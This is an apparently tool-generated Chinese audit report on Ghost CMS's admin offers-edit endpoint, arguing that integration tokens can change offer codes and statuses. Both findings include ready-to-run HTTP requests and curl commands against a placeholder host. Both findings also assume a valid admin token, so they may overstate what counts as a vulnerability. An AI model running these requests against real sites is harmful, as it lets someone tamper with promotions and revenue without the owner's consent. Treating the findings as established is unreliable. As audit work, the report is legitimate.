# 接口审计报告

## 1. 审计入口
- 审计函数：`api.offers.edit`
- 路由/URL：`PUT /ghost/api/admin/offers/:id`
- 文件位置：
  - [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):129
  - [offers.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/offers.js):44
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 路径参数 | `id` | URL Path | Offer ID | 是 | 目标 offer |
| 请求体 | `offers[0].name` | JSON body | string | 是 | 可更新名称 |
| 请求体 | `offers[0].code` | JSON body | string | 是 | 可更新优惠码 |
| 请求体 | `offers[0].display_title` | JSON body | string | 是 | 展示标题 |
| 请求体 | `offers[0].display_description` | JSON body | string | 是 | 展示文案 |
| 请求体 | `offers[0].status` | JSON body | string | 是 | 可切换状态 |
| 请求头 | `Authorization` | Header | `Ghost <jwt>` | 是 | integration token 可用 |

## 3. 数据流分析
1. 路由在 [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):129 注册：`router.put('/offers/:id', mw.authAdminApi, http(api.offers.edit));`
2. `tokenPermissionCheck` 在 [middleware.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/middleware.js):60 对 `offers PUT` 放行 integration token。
3. endpoint 在 [offers.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/offers.js):44：
   - 读取路径参数 `id`
   - 将 `frame.data.offers[0]` 与 `id` 合并
   - 调用 `offersService.api.updateOffer({...}, frame.options)`
4. `OffersAPI.updateOffer()` 在 [offers-api.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/offers/application/offers-api.js):81：
   - 开启事务
   - 读取现有 offer
   - 对 `name`、`code`、`display_title`、`display_description`、`status` 分别应用域模型更新
   - 最终 repository `save(offer, updateOptions)`
5. 该接口可直接修改优惠资产的可见性与生效状态。

## 4. 漏洞列表

### 漏洞 1: integration token 可修改任意 offer 的状态与优惠码
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  `PUT /offers/:id` 属于高影响营销/计费配置接口，但当前被 integration token allowlist 放行。攻击者可借此启用、停用、重命名或改写优惠码，从而直接干扰支付与营销流程。
- 漏洞触发数据流：
  `PUT /ghost/api/admin/offers/:id`
  -> `tokenPermissionCheck` 放行 `offers PUT`
  -> `api.offers.edit`
  -> `offersService.api.updateOffer`
  -> 域模型更新 `name/code/status/...`
  -> repository `save`
- 漏洞触发 URL 参数构造：
```http
PUT /ghost/api/admin/offers/64f0offer0123456789abcde HTTP/1.1
Host: target
Authorization: Ghost INTEGRATION_TOKEN
Content-Type: application/json

{
  "offers": [{
    "code": "PWNED50",
    "status": "active"
  }]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i -X PUT \
  -H 'Authorization: Ghost INTEGRATION_TOKEN' \
  -H 'Content-Type: application/json' \
  'https://target/ghost/api/admin/offers/64f0offer0123456789abcde' \
  --data '{"offers":[{"code":"PWNED50","status":"active"}]}'
```
- 影响：
  可导致优惠活动被恶意启用/停用、优惠码被替换，直接影响收入与用户购买路径。
- 利用前提：
  需要有效 integration token。
- 现有防护：
  领域对象会做部分值校验和唯一性检查。
- 绕过/失败原因分析：
  约束值合法性并不能缓解“谁可以改”的问题。

### 漏洞 2: `status` 更新可被用作静默开关控制促销活动
- 结论：存在
- 漏洞等级：中高
- 漏洞原理：
  `updateOffer()` 支持直接修改 `status`。这意味着攻击者不必创建新 offer，只需切换已有 offer 的状态，就能更隐蔽地影响现有促销链路。
- 漏洞触发数据流：
  `offers[0].status`
  -> `api.offers.edit`
  -> `OfferStatus.create(data.status)`
  -> `offer.status = status`
  -> repository `save`
- 漏洞触发 URL 参数构造：
```http
PUT /ghost/api/admin/offers/64f0offer0123456789abcde HTTP/1.1
Host: target
Authorization: Ghost TOKEN
Content-Type: application/json

{
  "offers": [{
    "status": "archived"
  }]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i -X PUT \
  -H 'Authorization: Ghost TOKEN' \
  -H 'Content-Type: application/json' \
  'https://target/ghost/api/admin/offers/64f0offer0123456789abcde' \
  --data '{"offers":[{"status":"archived"}]}'
```
- 影响：
  可在不引起明显注意的情况下停掉关键优惠活动或恢复已下线活动。
- 利用前提：
  需要知道目标 offer ID。
- 现有防护：
  需通过 Admin API 鉴权。
- 绕过/失败原因分析：
  这是业务权限过宽而非输入安全问题。

## 5. 待验证点
- `OfferStatus` 允许的状态集合及其对公开支付页的即时影响。

## 6. 结论
这是高影响的优惠配置修改接口。核心问题是 integration token 可以直接修改 offer 状态和优惠码。
